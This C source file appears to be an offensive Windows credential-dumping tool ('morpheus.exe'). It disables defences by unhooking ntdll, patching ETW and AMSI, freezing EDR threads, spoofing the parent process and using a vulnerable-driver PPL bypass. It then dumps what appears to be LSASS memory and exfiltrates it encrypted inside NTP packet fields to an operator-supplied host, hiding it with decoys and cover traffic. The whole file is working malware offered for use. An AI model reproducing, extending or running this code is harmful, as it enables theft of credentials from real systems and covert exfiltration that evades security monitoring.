    // fraction fields carry our payload (16 bytes into 4 × 4B fractions)
    memcpy(pkt + 20, payload,      4);  // Ref frac
    memcpy(pkt + 28, payload + 4,  4);  // Orig frac
    memcpy(pkt + 36, payload + 8,  4);  // Recv frac
    memcpy(pkt + 44, payload + 12, 4);  // Xmit frac
}

// Decoy: pure NTP poll with no data, server silently ignores
static void SendDecoyPacket(void) {
    uint8_t base[48] = {0};
    base[0] = (0 << 6) | (4 << 3) | 3;
    base[1] = 0;
    base[2] = (uint8_t)(g_profile->base_delay_ms >= 64000 ? 7 :
              g_profile->base_delay_ms >= 1000 ? 4 : 2);
    base[3] = (uint8_t)(-(20 + (rand() % 5)) & 0xFF);
    write_be32(base + 4, g_root_delay);
    write_be32(base + 8, g_root_dispersion);

    uint32_t now = ntp_now_seconds();
    write_be32(base + 16, now - (2 + rand() % 10));
    write_be32(base + 24, g_last_server_xmit);
    write_be32(base + 32, g_last_recv_ts);
    write_be32(base + 40, now);

    // fractions = realistic sub-second noise (not payload)
    uint32_t frac;
    frac = (rand() & 0xFFF) << 20; write_be32(base + 20, frac);
    frac = (rand() & 0xFFF) << 20; write_be32(base + 28, frac);
    frac = 0;                       write_be32(base + 36, frac);
    frac = (rand() & 0xFFF) << 20; write_be32(base + 44, frac);

    uint8_t out[320];
    int len = BuildNTPWithExtension(out, base);
    SendRawNTPMulti(out, len);
}


// =======================
//   SEND DATA FRAGMENT
// =======================
// Payload: [4B seq XOR mask][12B ChaCha20(data)]

static int SendDataFragment(uint32_t seq, const uint8_t *fragData, int fragLen) {
    uint8_t payload[PAYLOAD_SIZE] = {0};
    write_be32(payload, seq ^ g_seq_mask);
    int cpLen = MIN(fragLen, FRAGMENT_DATA_SIZE);
    if (cpLen > 0) memcpy(payload + 4, fragData, cpLen);

    uint8_t nonce[12];
    seq_to_nonce(seq, nonce);
    chacha20_crypt(g_key, nonce, payload + 4, FRAGMENT_DATA_SIZE);

    uint8_t base[48];
    BuildNTPPacket(base, payload);
    uint8_t out[320];
    int len = BuildNTPWithExtension(out, base);
    MaybeRebindSocket();
    return SendRawNTPMulti(out, len);
}

static int SendFECFragment(uint32_t block_idx, uint32_t parity_idx,
                           const uint8_t *parityData) {
    uint32_t fec_seq = 0x80000000u | (block_idx * BLOCK_M + parity_idx);
    uint8_t payload[PAYLOAD_SIZE] = {0};
    write_be32(payload, fec_seq ^ g_seq_mask);
    memcpy(payload + 4, parityData, FRAGMENT_DATA_SIZE);

    uint8_t nonce[12];
    seq_to_nonce(fec_seq, nonce);
    chacha20_crypt(g_key, nonce, payload + 4, FRAGMENT_DATA_SIZE);

    uint8_t base[48];
    BuildNTPPacket(base, payload);
    uint8_t out[320];
    int len = BuildNTPWithExtension(out, base);
    MaybeRebindSocket();
    return SendRawNTPMulti(out, len);
}

static int SendHeader(uint32_t totalFrags, uint32_t totalSize) {
    uint8_t payload[PAYLOAD_SIZE] = {0};
    write_be32(payload, 0xFFFFFFFF ^ g_seq_mask);
    write_be32(payload + 4, totalFrags);
    write_be32(payload + 8, totalSize);

    uint8_t nonce[12];
    seq_to_nonce(0xFFFFFFFF, nonce);
    chacha20_crypt(g_key, nonce, payload + 4, FRAGMENT_DATA_SIZE);

    uint8_t base[48];
    BuildNTPPacket(base, payload);
    uint8_t out[320];
    int len = BuildNTPWithExtension(out, base);
    return SendRawNTPMulti(out, len);
}

// =======================
//   EXFILTRATION CORE
// =======================
static int SendCompressedDump(char *data, size_t dataSize) {
    int totalFrags = (int)((dataSize + FRAGMENT_DATA_SIZE - 1) / FRAGMENT_DATA_SIZE);

    int numBlocks = (totalFrags + BLOCK_K - 1) / BLOCK_K;
    int totalFEC = numBlocks * BLOCK_M;
    int totalPkts = totalFrags + totalFEC;
    float etaSec = (totalPkts * (float)g_profile->base_delay_ms) / 1000.0f;

    SendHeader((uint32_t)totalFrags, (uint32_t)dataSize);

    int budget = GetBudget();
    if (budget > 0) {
        float budgetEta = totalPkts * 3600.0f / budget;
        printf("[+] %d data + %d FEC = %d packets, budget %d/hr → ETA ~%.0fs\n",
               totalFrags, totalFEC, totalPkts, budget, budgetEta);
    } else {
        printf("[+] %d data + %d FEC = %d packets, ETA ~%.0fs\n",
               totalFrags, totalFEC, totalPkts, etaSec);
    }
    Sleep(50);

    g_throttle_start = GetTickCount();
    g_throttle_count = 0;

    // --- shuffle send order ---
    int *order = malloc(totalFrags * sizeof(int));
    for (int i = 0; i < totalFrags; i++) order[i] = i;
    for (int i = totalFrags - 1; i > 0; i--) {
        int j = rand() % (i + 1);
        int t = order[i]; order[i] = order[j]; order[j] = t;
    }

    DWORD t0 = GetTickCount();
    int sent = 0;

    // --- send data fragments (RFC 5905 timing + decoys + cover traffic) ---
    int decoy_rate = 5 + (rand() % 11); // 5-15%, varies per session
    int cover_interval = 50 + (rand() % 100); // cover NTP every 50-150 pkts
    for (int k = 0; k < totalFrags; k++) {
        if ((k & 0x3FF) == 0) {
            if (CheckDebugger() || TimingCheck()) return 0;
        }
        if ((rand() % 100) < decoy_rate) {
            SendDecoyPacket();
            Sleep(profile_delay_ms(g_profile, sent));
        }
        // legitimate NTP cover traffic to real servers
        if (k > 0 && (k % cover_interval) == 0) {
            SendCoverNTP();
            cover_interval = 50 + (rand() % 100); // re-roll
        }

        int seq = order[k];
        int off = seq * FRAGMENT_DATA_SIZE;
        int rem = MIN((int)dataSize - off, FRAGMENT_DATA_SIZE);
        SendDataFragment((uint32_t)seq, (const uint8_t*)data + off, rem > 0 ? rem : 0);
        sent++;
        ThrottleCheck();
        if (sent % 5000 == 0 || sent == totalFrags) {
            DWORD elapsed = GetTickCount() - t0;
            float pps = elapsed > 0 ? (sent * 1000.0f / elapsed) : 0;
            float remSec = pps > 0 ? (totalPkts - sent) / pps : 0;
            printf("\r[*] %d/%d (%.1f%%) %.0f pkt/s ETA %.0fs   ",
                   sent, totalPkts, sent * 100.0f / totalPkts, pps, remSec);
            fflush(stdout);
        }
        int delay = profile_delay_ms(g_profile, sent);
        if (g_sleep_xor_key && delay > 50) {
            SleepEncrypt((char*)data, dataSize);
            Sleep(delay);
            SleepEncrypt((char*)data, dataSize);
        } else {
            Sleep(delay);
        }
    }
    free(order);

    // --- send FEC parity blocks ---
    int blockStart = 0;
    uint32_t blockIdx = 0;
    while (blockStart < totalFrags) {
        int k_block = MIN(BLOCK_K, totalFrags - blockStart);

        uint8_t fragBuf[BLOCK_K][FRAGMENT_DATA_SIZE];
        memset(fragBuf, 0, sizeof(fragBuf));
        for (int i = 0; i < k_block; i++) {
            int off = (blockStart + i) * FRAGMENT_DATA_SIZE;
            int rem = MIN((int)dataSize - off, FRAGMENT_DATA_SIZE);
            if (rem > 0) memcpy(fragBuf[i], data + off, rem);
        }

        uint8_t parBuf[BLOCK_M][FRAGMENT_DATA_SIZE];
        memset(parBuf, 0, sizeof(parBuf));
        rs_encode_block(fragBuf, k_block, parBuf, BLOCK_M);

        for (int j = 0; j < BLOCK_M; j++) {
            SendFECFragment(blockIdx, (uint32_t)j, parBuf[j]);
            sent++;
            ThrottleCheck();
            Sleep(profile_delay_ms(g_profile, sent));
        }

        blockIdx++;
        blockStart += k_block;
    }

    DWORD totalMs = GetTickCount() - t0;
    printf("\r[+] Done: %d packets in %.1fs (%.0f pkt/s)          \n",
           totalPkts, totalMs / 1000.0f, totalPkts * 1000.0f / (totalMs > 0 ? totalMs : 1));
    return totalFrags;
}

// =======================
//   RETRANSMISSION
// =======================
static void ProcessRetransmissions(const char *data, size_t dataSize) {
    for (int attempt = 0; attempt < MAX_RETRANS; attempt++) {
        SOCKET fb = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        struct sockaddr_in local = {0};
        local.sin_family = AF_INET;
        local.sin_port = htons(FEEDBACK_PORT);
        local.sin_addr.s_addr = INADDR_ANY;
        bind(fb, (struct sockaddr*)&local, sizeof(local));

        int tout = FEEDBACK_TIMEOUT;
        setsockopt(fb, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tout, sizeof(tout));

        char buf[65536]; // support up to ~16K missing fragments
        struct sockaddr_in sender;
        int slen = sizeof(sender);
        int len = recvfrom(fb, buf, sizeof(buf), 0, (struct sockaddr*)&sender, &slen);
        closesocket(fb);

        if (len < 4) break;

        uint32_t missingCount = ((uint8_t)buf[0] << 24) | ((uint8_t)buf[1] << 16) |
                                ((uint8_t)buf[2] << 8)  |  (uint8_t)buf[3];
        if (missingCount == 0) break;
        if ((int)len < 4 + (int)missingCount * 4) break;

        printf("[*] Feedback: %u missing. Retransmitting...\n", missingCount);
        for (uint32_t i = 0; i < missingCount; i++) {
            int off = 4 + i * 4;
            uint32_t seq = ((uint8_t)buf[off] << 24) | ((uint8_t)buf[off+1] << 16) |
                           ((uint8_t)buf[off+2] << 8) | (uint8_t)buf[off+3];
            int doff = seq * FRAGMENT_DATA_SIZE;
            int rem = MIN((int)dataSize - doff, FRAGMENT_DATA_SIZE);
            SendDataFragment(seq, (const uint8_t*)data + doff, rem > 0 ? rem : 0);
            Sleep(profile_delay_ms(g_profile, (int)i));
        }
        printf("[+] Retransmitted %u fragments.\n", missingCount);
    }
}

// =======================
//   KEY PARSING
// =======================
// Parse a 64-char hex string into 32 bytes
static BOOL ParseHexKey(const char *hex, uint8_t key[32]) {
    if (strlen(hex) != 64) return FALSE;
    for (int i = 0; i < 32; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%02x", &b) != 1) return FALSE;
        key[i] = (uint8_t)b;
    }
    return TRUE;
}

// =======================
//   MAIN
// =======================
int main(int argc, char **argv) {
    srand((unsigned int)time(NULL) ^ GetCurrentProcessId());

    if (CheckDebugger()) return 0;
    HideFromDebugger();
    UnhookNtdll();
    HellsGateInit();
    PatchETW();
    PatchAMSI();
    TimingInit();
    g_sleep_xor_key = (DWORD)GetTickCount() ^ (DWORD)GetCurrentProcessId();

    if (OP_FALSE(GetTickCount())) {
        InitWMIProvider();
        CleanEventLog();
        PatchETWSession();
        ResolveC2Config((const char*)_g_decoy[0]);
        InjectShellcode(NULL, 0);
        ValidateCertChain((const void*)_g_decoy, sizeof(_g_decoy));
    }

    init_gf();

    if (!EnableDebugPrivilege()) {
        printf("[!] Privilege elevation failed.\n");
        return 1;
    }

    InitNtpSocket();

    // --- parse arguments ---
    char target_ip[64] = {0};
    int target_port = 123;
    char keyHex[128] = {0};

    char driverPath[MAX_PATH] = {0};
    int noByovd = 0;
    int noNts = 0;
    int spoofPpid = 0;

    if (argc >= 4) {
        strncpy(target_ip, argv[1], 63);
        target_port = atoi(argv[2]);
        strncpy(keyHex, argv[3], 127);
    } else {
        printf("Usage: morpheus.exe <ip> <port> <key> [profile] [options]\n");
        printf("  Profiles: ghost (NTP poll, slow), shadow (burst, default), storm (iburst, fast)\n");
        printf("  --driver <path>  : RTCore64.sys for PPL bypass\n");
        printf("  --no-byovd       : skip PPL bypass\n");
        printf("  --no-nts         : skip NTS-KE handshake\n");
        printf("  --dest <ip:port> : additional destination (pool rotation, repeatable)\n");
        printf("  --budget <N>     : NTP packets/hour cap (0=unlimited, default=profile)\n");
        printf("  --spoof-ppid     : relaunch with spoofed parent process\n");
        printf("  Key: openssl rand -hex 32\n");
        return 1;
    }

    // parse optional args (position 4+)
    for (int i = 4; i < argc; i++) {
        if (_stricmp(argv[i], "--driver") == 0 && i + 1 < argc) {
            strncpy(driverPath, argv[++i], MAX_PATH - 1);
        } else if (_stricmp(argv[i], "--no-byovd") == 0) {
            noByovd = 1;
        } else if (_stricmp(argv[i], "--no-nts") == 0) {
            noNts = 1;
        } else if (_stricmp(argv[i], "--spoof-ppid") == 0) {
            spoofPpid = 1;
        } else if (_stricmp(argv[i], "--budget") == 0 && i + 1 < argc) {
            g_budget_override = atoi(argv[++i]);
        } else if (_stricmp(argv[i], "--dest") == 0 && i + 1 < argc) {
            // --dest ip:port (pool rotation, can repeat)
            char *arg = argv[++i];
            char *colon = strrchr(arg, ':');
            if (colon) {
                *colon = '\0';
                AddDestination(arg, atoi(colon + 1));
            } else {
                AddDestination(arg, target_port);
            }
        } else {
            // try as profile name
            int found = 0;
            for (int j = 0; j < NUM_PROFILES; j++) {
                if (_stricmp(argv[i], PROFILES[j].name) == 0) {
                    g_profile = &PROFILES[j];
                    found = 1;
                    break;
                }
            }
            if (!found) {
                printf("[!] Unknown argument '%s'.\n", argv[i]);
                return 1;
            }
        }
    }
    printf("[*] Profile: %s (base %dms jitter %dms, dump type %d, budget %d/hr)\n",
           g_profile->name, g_profile->base_delay_ms, g_profile->jitter_ms,
           g_profile->dump_type, GetBudget());

    if (!ParseHexKey(keyHex, g_key)) {
        printf("[!] Invalid key. Provide 64 hex chars (256-bit).\n");
        return 1;
    }
    init_seq_mask();

    // PPID spoofing: relaunch as child of explorer.exe
    if (spoofPpid) {
        if (RelaunchWithSpoofedParent(argc, argv)) return 0;
    }

    // Early cascade: re-unhook from a fresh suspended thread (before EDR instruments it)
    EarlyCascadeUnhook();

    // Telemetry flood: drown EDR with benign events before sensitive ops
    FloodTelemetry();

    // NTS-KE: TLS handshake to get real cookies (RFC 8915)
    if (!noNts) {
        printf("[*] NTS-KE: connecting to %s:%d...\n", target_ip, NTS_KE_PORT);
        if (NtsKeyExchange(target_ip)) {
            printf("[+] NTS-KE: %d cookies acquired\n", g_nts_num_cookies);
        } else {
            printf("[!] NTS-KE: failed (server not running?), using synthetic cookies\n");
        }
    }

    // --- find target ---
    wchar_t target[16];
    xdw(target, _xl, 9);

    DWORD pid = GetTargetProcessPID(target);
    if (!pid) { printf("[!] Target not found.\n"); return 1; }
    printf("[+] PID %lu\n", pid);

    // --- BYOVD: PPL bypass if needed ---
    BYOVD_CTX byovd = {0};
    int byovdActive = 0;

    if (!noByovd && IsLsassPPL(pid)) {
        printf("[*] Target is PPL protected.\n");
        if (driverPath[0]) {
            wchar_t wDriverPath[MAX_PATH];
            MultiByteToWideChar(CP_ACP, 0, driverPath, -1, wDriverPath, MAX_PATH);
            if (ByovdInit(&byovd, pid, wDriverPath)) {
                if (ByovdDisablePPL(&byovd)) {
                    byovdActive = 1;
                }
            }
            if (!byovdActive) {
                printf("[!] BYOVD failed. Use --no-byovd to skip, or fix driver path.\n");
                ByovdRestoreAndCleanup(&byovd);
                return 1;
            }
        } else {
            printf("[!] Target is PPL but no --driver specified. Use --driver <path>\n");
            printf("    Or --no-byovd to attempt dump anyway (will likely fail).\n");
            if (!noByovd) return 1;
        }
    }

    // --- freeze EDR threads, dump (spoofed callstack), thaw ---
    FreezeEDR();
    char *dumpBuf = NULL; size_t dumpSz = 0;
    if (!DumpSpoofed(pid, &dumpBuf, &dumpSz)) {
        ThawEDR();
        printf("[!] Dump failed.\n");
        if (byovdActive) ByovdRestoreAndCleanup(&byovd);
        return 1;
    }
    ThawEDR();
    printf("[+] Dumped %llu bytes.\n", (unsigned long long)dumpSz);

    // --- restore PPL ASAP (before exfil) ---
    if (byovdActive) {
        ByovdRestoreAndCleanup(&byovd);
        byovdActive = 0;
    }

    // --- compress ---
    char *compBuf = NULL; size_t compSz = 0;
    if (CompressBuffer(dumpBuf, dumpSz, &compBuf, &compSz) != Z_OK) {
        printf("[!] Compression failed.\n"); free(dumpBuf); return 1;
    }
    free(dumpBuf);
    printf("[+] Compressed to %llu bytes (%.1f%% ratio).\n", (unsigned long long)compSz, compSz * 100.0 / dumpSz);

    // --- setup destinations ---
    if (g_num_destinations == 0)
        AddDestination(target_ip, target_port);

    // --- exfiltrate ---
    int total = SendCompressedDump(compBuf, compSz);
    if (total < 0) { free(compBuf); return 1; }

    // --- retransmit ---
    ProcessRetransmissions(compBuf, compSz);

    free(compBuf);
    closesocket(ntp_sock);
    WSACleanup();
    printf("[+] Done.\n");
    return 0;
}
